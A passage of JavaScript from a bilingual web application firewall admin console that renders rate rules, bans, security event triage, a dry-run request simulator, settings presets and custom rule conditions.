          <span class="waf-cell-primary waf-cell-mono">${escapeText(rule.id)}</span>
          <div class="waf-tag-wrap">${scopePills.join("") || `<span class="waf-mini-pill">${escapeText(pickL("全部路径", "All Paths"))}</span>`}</div>
        </div>
      </td>
      <td class="waf-cell-mono">${escapeText(quotas.join(" · ") || "—")}</td>
      <td class="waf-cell-mono">${escapeText(rule.penalty_factor ? `${rule.penalty_factor}x · ${bans}` : bans)}</td>
      <td><span class="ui-badge ${rule.enabled === false ? "" : rule.action === "observe" ? "ui-badge--info" : "ui-badge--success"}">${escapeText(rule.enabled === false ? pickL("已停用", "Disabled") : rule.action === "observe" ? pickL("仅观察", "Observe") : pickL("拦截 429", "Deny 429"))}</span></td>
      <td class="ui-table__num">
        <div class="ui-table__actions">
          <button type="button" class="ui-btn ui-btn--secondary ui-btn--sm" data-rr-edit>${escapeText(pickL("编辑", "Edit"))}</button>
          <button type="button" class="ui-btn ui-btn--ghost ui-btn--sm" data-rr-del>${escapeText(pickL("删除", "Delete"))}</button>
        </div>
      </td>
    `;
    $("[data-rr-edit]", tr).addEventListener("click", () => openRateRuleModal(rule));
    $("[data-rr-del]", tr).addEventListener("click", async () => {
      const ok = await confirmAction({
        title: "删除频控规则",
        desc: pickL(`确认删除频控规则 ${rule.id}？`, `Delete rate rule ${rule.id}?`),
        acceptLabel: "删除",
        danger: true,
      });
      if (!ok) return;
      try {
        await apiJSON(`api/rate-rules/${encodeURIComponent(rule.id)}`, { method: "DELETE" });
        showStatus("频控规则已删除。", "success");
        await loadRateLimitsAndBans();
      } catch (err) {
        showStatus(err.message || "请求失败", "danger");
      }
    });
    tbody.append(tr);
  });
};

const renderAdaptiveBanForm = () => {
  const ab = appState.rateRules.adaptiveBan || {};
  if ($("#ab-enabled")) $("#ab-enabled").checked = Boolean(ab.enabled);
  if ($("#ab-window")) $("#ab-window").value = String(ab.window_sec ?? 60);
  if ($("#ab-score-threshold")) $("#ab-score-threshold").value = String(ab.score_threshold ?? 25);
  if ($("#ab-violation-threshold")) $("#ab-violation-threshold").value = String(ab.violation_threshold ?? 5);
  if ($("#ab-slowdown")) $("#ab-slowdown").value = String(ab.slowdown_factor ?? 0);
  if ($("#ab-durations")) {
    const durs = Array.isArray(ab.ban_durations_sec) ? ab.ban_durations_sec : [60, 300, 1800];
    $("#ab-durations").value = durs.join(", ");
  }
  appState.rateRules.dirty = false;
  if ($("#ab-dirty-badge")) $("#ab-dirty-badge").hidden = true;
};

const renderBans = () => {
  const tbody = $("#bans-list");
  const wrap = $("#bans-wrap");
  const empty = $("#bans-empty");
  const banner = $("#bans-degraded-banner");
  const bannerText = $("#bans-degraded-text");
  if (!tbody) return;
  tbody.replaceChildren();

  if (banner) {
    banner.hidden = appState.bans.available;
    if (bannerText && appState.bans.error) bannerText.textContent = appState.bans.error;
  }

  const items = appState.bans.items;
  if (!items.length) {
    if (wrap) wrap.hidden = true;
    if (empty) empty.hidden = !appState.bans.available;
    return;
  }
  if (wrap) wrap.hidden = false;
  if (empty) empty.hidden = true;

  items.forEach((ban) => {
    const tr = document.createElement("tr");
    tr.innerHTML = `
      <td class="waf-cell-mono">${escapeText(ban.source || ban.key)}</td>
      <td>
        <div class="waf-cell-stack">
          <span class="waf-cell-mono">${escapeText(ban.rule_id || "-")}</span>
          <span class="waf-cell-secondary">${escapeText(reasonLabel(ban.reason))}</span>
        </div>
      </td>
      <td><span class="ui-badge ui-badge--warning ui-badge--plain">${escapeText(pickL(`阶梯 ${ban.tier || 1}`, `Tier ${ban.tier || 1}`))}</span></td>
      <td class="waf-cell-mono">${escapeText(formatRemainingTTL(ban.ttl_ms))}</td>
      <td class="ui-table__num"><button type="button" class="ui-btn ui-btn--danger-soft ui-btn--sm" data-unban>${escapeText(pickL("解封", "Unban"))}</button></td>
    `;
    $("[data-unban]", tr).addEventListener("click", async () => {
      const ok = await confirmAction({
        title: "确认解封",
        desc: pickL(
          `确认解除 ${ban.source || ban.key} 的临时封禁？解封后该来源将立即恢复访问。`,
          `Remove temporary ban for ${ban.source || ban.key}? Access will resume immediately.`,
        ),
        acceptLabel: "解封",
        danger: true,
      });
      if (!ok) return;
      try {
        await apiJSON("api/bans/unban", {
          method: "POST",
          body: { agent_id: selectedAgentID, key: ban.key },
        });
        showStatus("已解除临时封禁。", "success");
        await loadBansOnly();
      } catch (err) {
        showStatus(err.message || "请求失败", "danger");
      }
    });
    tbody.append(tr);
  });
};

// ============================================================================
// Renderers: View 4 — Security Events Triage
// ============================================================================

const syncEventModePills = () => {
  $$("#event-mode-pills [data-event-mode]").forEach((btn) => {
    const active = btn.dataset.eventMode === appState.events.mode;
    btn.classList.toggle("is-active", active);
    btn.setAttribute("aria-pressed", active ? "true" : "false");
  });
  if ($("#event-mode")) $("#event-mode").value = appState.events.mode;
};

const renderEventFilterChips = () => {
  const box = $("#event-active-chips");
  if (!box) return;
  const ev = appState.events;
  const chips = [];
  if (ev.mode) chips.push({ key: "mode", label: `${pickL("处置", "Disposition")}: ${ev.mode}` });
  if (ev.q) chips.push({ key: "q", label: `${pickL("搜索", "Query")}: ${ev.q}` });
  if (ev.since) chips.push({ key: "since", label: `${pickL("时间", "Time")}: ${ev.since}` });
  if (ev.path) chips.push({ key: "path", label: `${pickL("路径", "Path")}: ${ev.path}` });
  if (ev.category) chips.push({ key: "category", label: `${pickL("分类", "Category")}: ${categoryLabel(ev.category)}` });
  if (ev.rule_id) chips.push({ key: "rule_id", label: `${pickL("规则", "Rule")}: ${ev.rule_id}` });
  if (ev.source) chips.push({ key: "source", label: `${pickL("来源", "Source")}: ${ev.source}` });

  box.replaceChildren();
  box.hidden = chips.length === 0;
  chips.forEach((chip) => {
    const btn = document.createElement("button");
    btn.type = "button";
    btn.className = "waf-filter-chip";
    btn.innerHTML = `<span>${escapeText(chip.label)}</span><span aria-hidden="true">×</span>`;
    btn.addEventListener("click", () => {
      ev[chip.key] = "";
      ev.cursorStack = [""];
      ev.cursorIndex = 0;
      syncEventFilterInputs();
      loadEvents();
    });
    box.append(btn);
  });
};

const syncEventFilterInputs = () => {
  const ev = appState.events;
  syncEventModePills();
  if ($("#event-query")) $("#event-query").value = ev.q;
  if ($("#event-since")) $("#event-since").value = ev.since;
  if ($("#event-path")) $("#event-path").value = ev.path;
  if ($("#event-category")) $("#event-category").value = ev.category;
  if ($("#event-rule-id")) $("#event-rule-id").value = ev.rule_id;
  if ($("#event-source")) $("#event-source").value = ev.source;
};

const renderEvents = () => {
  const ev = appState.events;
  const tbody = $("#event-list");
  const wrap = $("#event-table-wrap");
  const empty = $("#event-empty");
  const emptyDesc = $("#event-empty-desc");
  const pager = $("#event-pagination");
  if (!tbody) return;

  renderEventFilterChips();
  tbody.replaceChildren();

  if (!ev.items.length) {
    if (wrap) wrap.hidden = true;
    if (empty) empty.hidden = false;
    if (emptyDesc) {
      emptyDesc.textContent = !ev.available
        ? "宿主事件记录暂时不可用。"
        : ev.q || ev.mode || ev.path || ev.category || ev.rule_id || ev.source || ev.since
          ? "当前记录中没有符合条件的事件，请调整筛选条件。"
          : "宿主当前未返回符合条件的事件记录，不能据此判断未发生攻击。";
    }
    if (pager) pager.hidden = true;
    return;
  }

  if (wrap) wrap.hidden = false;
  if (empty) empty.hidden = true;

  ev.items.forEach((item) => {
    const tr = document.createElement("tr");
    const ruleText = item.rule_id
      ? item.rule_id
      : isLegacyMissingRuleEvent(item)
        ? pickL("规则 ID 未上报（请升级节点 Agent）", "Rule ID not reported (upgrade node Agent)")
        : reasonLabel(item.reason, item);
    const metaParts = [];
    if (item.category) metaParts.push(categoryLabel(item.category));
    if (Number(item.score) > 0) metaParts.push(pickL(`分值 ${item.score}`, `Score ${item.score}`));
    if (item.source_address) metaParts.push(item.source_address);
    tr.innerHTML = `
      <td class="waf-cell-mono waf-cell-time">${escapeText(formatEventTime(item.created_at))}</td>
      <td>
        <div class="waf-cell-stack">
          <span class="waf-cell-primary"><span class="waf-method-tag">${escapeText(item.method || "GET")}</span>${escapeText(item.site || pickL("未标记站点", "Unlabeled Site"))}</span>
          <span class="waf-cell-secondary waf-cell-mono">${escapeText(item.path || "/")}</span>
        </div>
      </td>
      <td>
        <div class="waf-cell-stack">
          <span class="waf-cell-mono waf-cell-rule">${escapeText(ruleText)}</span>
          ${metaParts.length ? `<span class="waf-cell-secondary">${escapeText(metaParts.join(" · "))}</span>` : ""}
        </div>
      </td>
      <td>${eventBadgeHTML(item)}</td>
      <td class="ui-table__num"><button type="button" class="ui-btn ui-btn--secondary ui-btn--sm" aria-label="${escapeText(pickL("查看事件详情", "View event details"))}">${escapeText(pickL("详情", "Details"))}</button></td>
    `;
    const btn = $("button", tr);
    btn.addEventListener("click", () => openEventDetail(item));
    tbody.append(tr);
  });

  if (pager) {
    const hasPrev = ev.cursorIndex > 0;
    const hasNext = Boolean(ev.nextCursor);
    pager.hidden = !hasPrev && !hasNext;
    pager.innerHTML = `
      <span>${escapeText(pickL(`本页 ${ev.items.length} 条 · 游标分页`, `${ev.items.length} on page · Cursor pagination`))}</span>
      <div class="ui-row">
        <button type="button" class="ui-btn ui-btn--secondary ui-btn--sm" id="ev-prev-page" ${hasPrev ? "" : "disabled"}>${escapeText(pickL("上一页", "Previous"))}</button>
        <button type="button" class="ui-btn ui-btn--secondary ui-btn--sm" id="ev-next-page" ${hasNext ? "" : "disabled"}>${escapeText(pickL("下一页", "Next"))}</button>
      </div>
    `;
    const prevBtn = $("#ev-prev-page", pager);
    const nextBtn = $("#ev-next-page", pager);
    if (prevBtn) {
      prevBtn.addEventListener("click", () => {
        if (ev.cursorIndex > 0) {
          ev.cursorIndex -= 1;
          loadEvents();
        }
      });
    }
    if (nextBtn) {
      nextBtn.addEventListener("click", () => {
        if (ev.nextCursor) {
          ev.cursorStack = ev.cursorStack.slice(0, ev.cursorIndex + 1);
          ev.cursorStack.push(ev.nextCursor);
          ev.cursorIndex += 1;
          loadEvents();
        }
      });
    }
  }
};

const jumpToEvents = (filters = {}) => {
  const ev = appState.events;
  ev.mode = filters.mode || "";
  ev.q = filters.q || "";
  ev.since = filters.since || "";
  ev.path = filters.path || "";
  ev.category = filters.category || "";
  ev.rule_id = filters.rule_id || "";
  ev.source = filters.source || "";
  ev.cursorStack = [""];
  ev.cursorIndex = 0;
  syncEventFilterInputs();
  if (ev.path || ev.category || ev.rule_id || ev.source) {
    const panel = $("#event-adv-panel");
    const toggle = $("#event-adv-toggle");
    if (panel) panel.hidden = false;
    if (toggle) {
      toggle.setAttribute("aria-expanded", "true");
      toggle.textContent = "收起筛选";
    }
  }
  switchView("events");
};

// ============================================================================
// Renderers: View 5 — Interactive Dry-Run Simulator
// ============================================================================

const syncSimulatorEntryOptions = () => {
  const sel = $("#sim-entry");
  if (!sel) return;
  const current = sel.value;
  sel.replaceChildren();
  const def = document.createElement("option");
  def.value = "";
  def.textContent = pickL("全局默认策略", "Global Default Policy");
  sel.append(def);
  appState.entries.forEach((e) => {
    const opt = document.createElement("option");
    opt.value = e.rule_ref;
    opt.textContent = `#${e.rule_ref} · ${e.frontend_url || e.backend || ""}`;
    sel.append(opt);
  });
  sel.value = current;
};

const fillSimulator = (data) => {
  if ($("#sim-method") && data.method) $("#sim-method").value = data.method;
  if ($("#sim-host") && data.host !== undefined) $("#sim-host").value = data.host;
  if ($("#sim-source-ip") && data.source_ip !== undefined) $("#sim-source-ip").value = data.source_ip;
  if ($("#sim-path") && data.path !== undefined) $("#sim-path").value = data.path;
  if ($("#sim-query") && data.query !== undefined) $("#sim-query").value = data.query;
  if ($("#sim-headers") && data.headers !== undefined) $("#sim-headers").value = data.headers;
  if ($("#sim-body") && data.body !== undefined) $("#sim-body").value = data.body;
  if ($("#sim-truncated") && data.body_truncated !== undefined) $("#sim-truncated").checked = Boolean(data.body_truncated);
};

const renderSimResult = () => {
  const box = $("#sim-result");
  const empty = $("#sim-result-empty");
  const res = appState.simResult;
  if (!box) return;
  if (!res) {
    box.hidden = true;
    if (empty) empty.hidden = false;
    return;
  }
  if (empty) empty.hidden = true;
  box.hidden = false;

  const isDeny = res.disposition === "deny" || res.action === "deny";
  const isObserve = !isDeny && (res.disposition === "observe" || (Array.isArray(res.matched_rules) && res.matched_rules.length > 0));
  const tone = isDeny ? "danger" : isObserve ? "info" : "success";
  const verdictText = isDeny
    ? pickL(`拦截 ${res.status_code || 403}`, `BLOCK ${res.status_code || 403}`)
    : isObserve
      ? pickL("仅观察命中", "OBSERVE MATCH")
      : pickL("放行", "ALLOW");

  const score = Number(res.score) || 0;
  const threshold = Math.max(1, Number(res.anomaly_threshold ?? res.threshold) || 5);
  const maxScale = Math.max(threshold * 1.5, score, 10);
  const scorePct = Math.min(100, Math.round((score / maxScale) * 100));
  const tickPct = Math.min(98, Math.round((threshold / maxScale) * 100));

  const matched = Array.isArray(res.matched_rules) ? res.matched_rules : [];
  const excluded = Array.isArray(res.excluded_by) ? res.excluded_by : Array.isArray(res.excluded_rules) ? res.excluded_rules : [];
  const norm = res.normalized || {};

  box.innerHTML = `
    <div class="waf-verdict-hero" data-tone="${tone}">
      <div class="waf-verdict-hero__top">
        <h4 class="waf-verdict-hero__title">${escapeText(verdictText)}</h4>
        <div class="waf-tag-wrap">
          <span class="waf-mini-pill">${escapeText(`${pickL("模式", "Mode")}: ${modeLabel(res.effective_mode)}`)}</span>
          <span class="waf-mini-pill">${escapeText(`${pickL("档位", "Profile")}: ${profileLabel(res.effective_profile)}`)}</span>
          <span class="waf-mini-pill">HTTP ${escapeText(res.status_code || 200)}</span>
        </div>
      </div>
      <span class="waf-cell-secondary">${escapeText(reasonLabel(res.reason))}</span>
    </div>

    <div class="waf-score-gauge">
      <div class="waf-score-gauge__head">
        <strong>${escapeText(pickL("异常评分标尺", "Anomaly Score Gauge"))}</strong>
        <span class="waf-cell-mono">${escapeText(`${score} / ${threshold}`)}</span>
      </div>
      <div class="waf-score-gauge__track">
        <div class="waf-score-gauge__fill" data-exceeded="${score >= threshold ? "true" : "false"}" style="width:${scorePct}%"></div>
        <div class="waf-score-gauge__tick" style="left:${tickPct}%" title="${escapeText(`${pickL("阈值", "Threshold")} ${threshold}`)}"></div>
      </div>
    </div>

    <div class="waf-drawer-section">
      <h4 class="waf-subhead">${escapeText(pickL("命中规则明细", "Matched Rules Breakdown"))} (${matched.length})</h4>
      ${
        matched.length
          ? matched
              .map(
                (r) => `
          <div class="waf-sim-rule-card">
            <div class="waf-cell-stack">
              <span class="waf-cell-primary waf-cell-mono">${escapeText(r.rule_id)}</span>
              <div class="waf-tag-wrap">
                <span class="waf-mini-pill">${escapeText(r.source || "managed")}</span>
                ${r.category ? `<span class="waf-mini-pill">${escapeText(categoryLabel(r.category))}</span>` : ""}
                ${r.target ? `<span class="waf-mini-pill">${escapeText(r.target)}</span>` : ""}
              </div>
            </div>
            <div class="waf-tag-wrap">
              <span class="ui-badge ui-badge--warning ui-badge--plain">+${escapeText(r.score || 0)}</span>
              <span class="ui-badge ${r.action === "deny" ? "ui-badge--danger" : "ui-badge--info"} ui-badge--plain">${escapeText(actionLabel(r.action || "observe"))}</span>
            </div>
          </div>`,
              )
              .join("")
          : `<div class="waf-inline-empty">${escapeText(pickL("未命中任何规则", "No rules matched"))}</div>`
      }
    </div>

    ${
      excluded.length
        ? `<div class="waf-drawer-section">
            <h4 class="waf-subhead">${escapeText(pickL("命中的放行例外", "Applied Exclusions"))} (${excluded.length})</h4>
            <div class="waf-tag-wrap">${excluded
              .map((ex) => `<span class="waf-mini-pill waf-mini-pill--accent waf-cell-mono">${escapeText(ex.exclusion_id || ex.rule_id || ex.path_prefix || "excluded")}</span>`)
              .join("")}</div>
          </div>`
        : ""
    }

    ${
      res.matched_sample
        ? `<div class="waf-drawer-section">
            <h4 class="waf-subhead">${escapeText(pickL("脱敏命中载荷", "Redacted Matched Payload"))}</h4>
            <pre class="waf-code-block">${escapeText(res.matched_sample)}</pre>
          </div>`
        : ""
    }

    <details class="ui-help">
      <summary>${escapeText(pickL("规范化解码视图", "Normalized Decoding Views"))}</summary>
      <div class="ui-help__body waf-drawer-stack">
        <div>
          <div class="waf-detail-item__label">${escapeText(pickL("路径 (原始 → 规范化)", "Path (Raw → Canonical)"))}</div>
          <pre class="waf-code-block">${escapeText(`${appState.simRequest?.path || "/"}  →  ${norm.path_canonical || norm.path_decoded || "/"}`)}</pre>
        </div>
        ${
          norm.query || appState.simRequest?.query
            ? `<div>
                <div class="waf-detail-item__label">${escapeText(pickL("查询参数 (规范化)", "Query (Normalized)"))}</div>
                <pre class="waf-code-block">${escapeText(norm.query || "-")}</pre>
              </div>`
            : ""
        }
        ${
          norm.body || appState.simRequest?.body
            ? `<div>
                <div class="waf-detail-item__label">${escapeText(pickL("请求体 (规范化)", "Body (Normalized)"))}</div>
                <pre class="waf-code-block">${escapeText(norm.body || "-")}</pre>
              </div>`
            : ""
        }
      </div>
    </details>
  `;
};

// ============================================================================
// Drawers & Modals: Event Detail, Global Settings, Overlay, Custom Rule, Exclusion, Rate Rule, Import
// ============================================================================

const setEventExclusionsOpen = (open) => {
  const choices = $("#event-exclusion-options");
  choices.hidden = !open;
  $("#event-exclusion-toggle").setAttribute("aria-expanded", String(open));
  if (open) $("button:not([hidden]):enabled", choices)?.focus();
};

const openEventDetail = (ev) => {
  appState.currentEvent = ev;
  const ipAction = $("#event-to-ip");
  if (ipAction) ipAction.hidden = !window.WAFIPPanel?.validAddress(ev.source_address?.trim());
  const body = $("#event-detail");
  if (!body) return;
  const excl = eventDetailExclusionState(ev);
  const ruleDisplay = ev.rule_id
    ? ev.rule_id
    : excl.legacyMissingRule
      ? pickL("规则 ID 未上报（请升级节点 Agent）", "Rule ID not reported (upgrade node Agent)")
      : reasonLabel(ev.reason, ev);

  const copyable = (label, value, id) => `
    <div class="waf-detail-item">
      <span class="waf-detail-item__label">${escapeText(label)}</span>
      <div class="waf-event-value">
        <span class="waf-cell-mono">${escapeText(value || "-")}</span>
        ${value ? `<button id="${id}" type="button" class="ui-btn ui-btn--ghost ui-btn--sm" aria-label="${escapeText(pickL("复制" + label, "Copy " + label))}">${escapeText(pickL("复制", "Copy"))}</button>` : ""}
      </div>
    </div>`;
  const notes = reasonLabel(ev.reason, ev);
  const showNotes = notes !== ruleDisplay && (excl.legacyMissingRule || (ev.reason && !["rule_match", "rule_matched"].includes(ev.reason)));
  body.innerHTML = `
    <div class="waf-drawer-stack">
      <div class="ui-row waf-event-meta">
        ${eventBadgeHTML(ev)}
        ${ev.category ? `<span>${escapeText(categoryLabel(ev.category))}</span>` : ""}
        ${Number(ev.score) > 0 ? `<span>${escapeText(pickL(`异常分 ${ev.score}`, `Score ${ev.score}`))}</span>` : ""}
        <time>${escapeText(formatEventTime(ev.created_at))}</time>
      </div>
      <div class="waf-detail-item">
        <span class="waf-detail-item__label">${escapeText(pickL("请求摘要", "Request Summary"))}</span>
        <span class="waf-cell-mono">${escapeText(`${ev.method || "GET"} ${ev.site || ""}${ev.path || "/"}`)}</span>
      </div>
      ${copyable(pickL("来源地址", "Source IP"), ev.source_address, "copy-event-ip")}
      <div class="waf-detail-item">
        <span class="waf-detail-item__label">${escapeText(pickL("命中规则", "Matched Rule"))}</span>
        <span class="waf-cell-mono">${escapeText(ruleDisplay)}</span>
        ${showNotes ? `<span>${escapeText(notes)}</span>` : ""}
      </div>
      ${ev.matched_sample ? `
        <div class="waf-detail-item">
          <div class="ui-row">
            <span class="waf-detail-item__label">${escapeText(pickL("脱敏命中载荷", "Redacted Matched Payload"))}</span>
            <span class="ui-spacer"></span>
            <button id="copy-event-sample" type="button" class="ui-btn ui-btn--ghost ui-btn--sm">${escapeText(pickL("复制", "Copy"))}</button>
          </div>
          <pre class="waf-code-block">${escapeText(ev.matched_sample)}</pre>
        </div>` : ""}
      ${ev.event_id || ev.request_id ? `
        <details class="waf-event-trace">
          <summary>${escapeText(pickL("追踪信息", "Trace details"))}</summary>
          ${ev.event_id ? copyable(pickL("事件追踪号", "Event ID"), ev.event_id, "copy-event-id") : ""}
          ${ev.request_id ? copyable(pickL("请求追踪号", "Request ID"), ev.request_id, "copy-request-id") : ""}
        </details>` : ""}
    </div>
  `;

  for (const [selector, value] of [
    ["#copy-event-id", ev.event_id], ["#copy-request-id", ev.request_id],
    ["#copy-event-ip", ev.source_address], ["#copy-event-sample", ev.matched_sample],
  ]) {
    const button = $(selector, body);
    button?.addEventListener("click", () => copyText(value, button));
  }

  // Always show the effective scope before opening the editor, including
  // on touch screens where a hover preview is unavailable.
  const path = excl.prefillPath;
  const target = path ? pickL("路径前缀 " + path, "Path prefix " + path) : pickL("全部路径", "All paths");
  const showOption = (selector, allowed, description) => {
    const button = $(selector);
    button.hidden = !allowed;
    $("small", button).textContent = allowed ? description : "";
  };
  showOption("#event-create-exclusion", excl.canExcludeRule, `${ev.rule_id} · ${target}`);
  showOption("#event-exclude-group", excl.canExcludeGroup, `${categoryLabel(ev.category)} · ${target}`);
  showOption("#event-exclude-path", excl.canExcludePath, pickL(
    `跳过全部 Web 检查 · 路径前缀 ${path}`, `Skip all Web checks · Path prefix ${path}`));
  $("#event-exclusion-toggle").hidden = !(excl.canExcludeRule || excl.canExcludeGroup || excl.canExcludePath);
  setEventExclusionsOpen(false);
  openModal($("#event-dialog"));
};

const openSettingsDrawer = async () => {
  const trigger = $("#open-settings-btn");
  if (!selectedAgentID || !appState.overview || trigger.disabled) return;
  trigger.disabled = true;
  trigger.setAttribute("aria-busy", "true");
  // Presets are optional. A late response must never restore form fields over
  // a draft. Only a fresh settings response can open an editable drawer.
  if (!appState.presets.length) {
    readLatest("presets", "api/presets", (data) => {
      appState.presets = data.presets;
      if ($("#settings-drawer").open) renderPresets();
    }, () => {});
  }
  try {
    await readLatest("settings", "api/settings", (data) => {
      appState.settings = data;
      renderSettingsDrawer();
      openModal($("#settings-drawer"));
    });
  } finally {
    trigger.disabled = false;
    trigger.removeAttribute("aria-busy");
  }
};

const setBodyWindow = (select, value) => {
  // The API accepts every integer from 4096 through 65536. Keep custom
  // values editable even when they are outside the common KiB choices.
  select.querySelector("[data-custom-window]")?.remove();
  if (![...select.options].some(item => item.value === String(value))) {
    const option = new Option(value + " B", String(value));
    option.dataset.customWindow = "";
    select.append(option);
  }
  select.value = String(value);
};

const renderSettingsDrawer = () => {
  const s = appState.settings || {};
  if ($("#cfg-default-mode")) $("#cfg-default-mode").value = s.default_mode || "observe";
  if ($("#cfg-profile")) $("#cfg-profile").value = s.profile || "balanced";
  if ($("#cfg-threshold")) $("#cfg-threshold").value = String(s.anomaly_threshold ?? 0);
  setBodyWindow($("#cfg-body-bytes"), s.body_inspect_max_bytes);
  if ($("#cfg-body-trunc")) $("#cfg-body-trunc").value = s.body_truncated_action || "observe_skip";
  if ($("#cfg-block-status")) $("#cfg-block-status").value = String(s.block_response?.status_code || 0);
  if ($("#cfg-block-message")) $("#cfg-block-message").value = s.block_response?.message || "";
  appState.settingsDirty = false;
  if ($("#settings-dirty-badge")) $("#settings-dirty-badge").hidden = true;

  renderPresets();
};

const renderPresets = () => {
  const s = appState.settings || {};
  const grid = $("#preset-grid");
  if (!grid) return;
  grid.replaceChildren();
  appState.presets.forEach((p) => {
    const ps = p.settings || {};
    const isMatch =
      s.default_mode === ps.default_mode &&
      s.profile === ps.profile &&
      Number(s.body_inspect_max_bytes) === Number(ps.body_inspect_max_bytes);
    const btn = document.createElement("button");
    btn.type = "button";
    btn.className = `waf-preset-card${isMatch ? " is-active" : ""}`;
    btn.dataset.presetId = p.id;
    const kb = Math.round((Number(ps.body_inspect_max_bytes) || 8192) / 1024);
    btn.innerHTML = `
      <div class="waf-preset-card__head">
        <span class="waf-preset-card__name">${escapeText(isEn() ? p.name_en || p.id : p.name_zh || p.id)}</span>
        <span class="waf-mini-pill waf-mini-pill--accent">${escapeText(profileLabel(ps.profile))}</span>
      </div>
      <p class="waf-preset-card__desc">${escapeText(isEn() ? p.desc_en || "" : p.desc_zh || "")}</p>
      <div class="waf-tag-wrap">
        <span class="waf-mini-pill">${escapeText(modeLabel(ps.default_mode))}</span>
        <span class="waf-mini-pill">${escapeText(pickL(`阈值 ${ps.anomaly_threshold || 5}`, `Threshold ${ps.anomaly_threshold || 5}`))}</span>
        <span class="waf-mini-pill">${kb} KiB</span>
      </div>
    `;
    btn.addEventListener("click", () => applyPresetWithPreview(p));
    grid.append(btn);
  });
};

const applyPresetWithPreview = async (preset) => {
  try {
    const drawer = $("#settings-drawer");
    if (!drawer.open || controlsLocked) return;
    const settings = appState.settings;
    let pv;
    const okPreview = await readLatest("preset-preview", "api/presets/apply", (data) => {
      if (data.preset.id === preset.id) pv = data.preview;
    }, undefined, { method: "POST", body: { preset_id: preset.id, dry_run: true } });
    if (!okPreview || !drawer.open || settings !== appState.settings) return;
    if (!pv) throw new Error(pickL("预设已变化，请重新选择", "The preset changed. Select it again."));
    const kb = Math.round((Number(pv.body_inspect_max_bytes) || 8192) / 1024);
    const diffHTML = `
      <div class="waf-diff-list">
        <div class="waf-diff-row"><span>${escapeText(pickL("默认模式", "Default Mode"))}</span><strong>${escapeText(modeLabel(pv.default_mode))}</strong></div>
        <div class="waf-diff-row"><span>${escapeText(pickL("防护档位", "Profile"))}</span><strong>${escapeText(profileLabel(pv.profile))}</strong></div>
        <div class="waf-diff-row"><span>${escapeText(pickL("异常评分阈值", "Anomaly Threshold"))}</span><strong>${escapeText(pv.anomaly_threshold ?? 5)}</strong></div>
        <div class="waf-diff-row"><span>${escapeText(pickL("请求体检查窗口", "Body Window"))}</span><strong>${kb} KiB</strong></div>
        ${Number(pv.exclusions_added) > 0 ? `<div class="waf-diff-row"><span>${escapeText(pickL("新增预设例外", "Exclusions Added"))}</span><strong>+${escapeText(pv.exclusions_added)}</strong></div>` : ""}
      </div>
    `;
    const name = isEn() ? preset.name_en || preset.id : preset.name_zh || preset.id;
    const ok = await confirmAction({
      title: "确认应用预设",
      desc: pickL(`确认将全局策略切换为「${name}」？自定义规则将保持不变。`, `Apply preset "${name}" to global policy? Your custom rules remain intact.`),
      acceptLabel: "应用预设",
      bodyHTML: diffHTML,
    });
    if (!ok || !drawer.open || settings !== appState.settings) return;
    await apiJSON("api/presets/apply", {
      method: "POST",
      body: { preset_id: preset.id, dry_run: false },
    });
    closeModal($("#settings-drawer"));
    showStatus(`已应用预设：${name}`, "success");
    await loadOverview();
  } catch (err) {
    showStatus(err.message || "请求失败", "danger");
  }
};

const openOverlayDrawer = (entry) => {
  appState.editingEntry = entry;
  const ov = entry.overlay || {};
  if ($("#overlay-dialog-subtitle")) {
    $("#overlay-dialog-subtitle").textContent = `${entry.frontend_url || "#" + entry.rule_ref} (#${entry.rule_ref})`;
  }
  if ($("#ov-mode")) $("#ov-mode").value = ov.mode || "";
  if ($("#ov-profile")) $("#ov-profile").value = ov.profile || "";
  if ($("#ov-threshold")) $("#ov-threshold").value = String(ov.anomaly_threshold || 0);
  setBodyWindow($("#ov-body-bytes"), ov.body_inspect_max_bytes || 0);
  if ($("#ov-body-trunc")) $("#ov-body-trunc").value = ov.body_truncated_action || "";
  if ($("#ov-block-status")) $("#ov-block-status").value = String(ov.block_response?.status_code || 0);
  if ($("#ov-block-message")) $("#ov-block-message").value = ov.block_response?.message || "";

  const disabledSet = new Set(Array.isArray(ov.disabled_groups) ? ov.disabled_groups : []);
  const box = $("#ov-disabled-groups");
  if (box) {
    box.replaceChildren();
    CATEGORIES.forEach((cat) => {
      const label = document.createElement("label");
      label.className = "waf-toggle-pill";
      label.innerHTML = `<input type="checkbox" value="${escapeText(cat.key)}" ${disabledSet.has(cat.key) ? "checked" : ""}/><span>${escapeText(pickL(cat.zh, cat.en))}</span>`;
      box.append(label);
    });
  }
  openModal($("#overlay-dialog"));
};

const renderCustomRuleConditions = (conditions) => {
  const list = $("#custom-conditions-list");
  if (!list) return;
  list.replaceChildren();
  const rows = Array.isArray(conditions) && conditions.length ? conditions : [{ field: "path", operator: "prefix", value: "/", negate: false, raw: false }];
  rows.forEach((cond) => addConditionRow(cond));
  updateCustomRulePreview();
};

const addConditionRow = (cond = { field: "path", operator: "contains", value: "", header_name: "", negate: false, raw: false }) => {
  const list = $("#custom-conditions-list");
  if (!list || $$(".waf-condition-row", list).length >= 8) return;
  const row = document.createElement("div");
  row.className = "waf-condition-row";
  row.innerHTML = `
    <div class="waf-condition-row__grid">
      <select class="ui-select" data-cond-field aria-label="${escapeText(pickL("检查目标", "Field"))}">
        ${CONDITION_FIELDS.map((f) => `<option value="${f.value}"${cond.field === f.value ? " selected" : ""}>${escapeText(pickL(f.zh, f.en))}</option>`).join("")}
      </select>
      <select class="ui-select" data-cond-op aria-label="${escapeText(pickL("算子", "Operator"))}">
        ${CONDITION_OPERATORS.map((o) => `<option value="${o.value}"${cond.operator === o.value ? " selected" : ""}>${escapeText(pickL(o.zh, o.en))}</option>`).join("")}
      </select>
      <input class="ui-input" type="text" data-cond-value value="${escapeText(cond.value || "")}" placeholder="${escapeText(pickL("匹配值", "Match Value"))}" />
    </div>
    <div class="waf-condition-row__header" ${cond.field === "header" ? "" : "hidden"}>
      <input class="ui-input" type="text" data-cond-header value="${escapeText(cond.header_name || "")}" placeholder="${escapeText(pickL("请求头名，如 X-Forwarded-For", "Header name, e.g. X-Forwarded-For"))}" />
    </div>
    <div class="waf-condition-row__footer">
      <div class="ui-row">
        <label class="waf-toggle-pill"><input type="checkbox" data-cond-negate ${cond.negate ? "checked" : ""}/><span>${escapeText(pickL("取反", "Negate"))}</span></label>
        <label class="waf-toggle-pill"><input type="checkbox" data-cond-raw ${cond.raw ? "checked" : ""}/><span>${escapeText(pickL("原始视图", "Raw View"))}</span></label>
      </div>
